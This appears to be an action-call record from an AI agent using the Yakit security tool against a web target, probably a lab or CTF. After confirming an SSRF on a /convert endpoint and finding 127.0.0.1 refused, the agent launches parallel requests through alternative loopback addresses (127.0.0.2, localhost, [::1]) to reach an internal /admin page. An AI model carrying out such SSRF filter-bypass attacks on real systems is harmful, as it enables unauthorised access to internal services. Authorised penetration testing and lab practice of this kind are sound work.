# Action Call Record

## Action

- Name: tool_compose
- Human Readable Thought: SSRF确认存在但127.0.0.1被refused，并行测试其他loopback变体

## Params

```json
{"@action":"tool_compose","human_readable_thought":"SSRF确认存在但127.0.0.1被refused，并行测试其他loopback变体","identifier":"ssrf_alt_loopback_batch","next_movements":[{"id":"ssrf_try_alt_loopback","op":"doing"}],"server_name":"yakit","tool_compose_payload":"[{\"call_id\":\"n1_ssrf_127_0_0_2\",\"tool_name\":\"do_http_request\",\"call_intent\":\"用url=http://127.0.0.2:32817/admin通过/convert SSRF访问admin\",\"depends_on\":[]},{\"call_id\":\"n2_ssrf_localhost\",\"tool_name\":\"do_http_request\",\"call_intent\":\"用url=http://localhost:32817/admin通过/convert SSRF访问admin\",\"depends_on\":[]},{\"call_id\":\"n3_ssrf_ipv6\",\"tool_name\":\"do_http_request\",\"call_intent\":\"用url=http://[::1]:32817/admin通过/convert SSRF访问admin\",\"depends_on\":[]}]"}
```

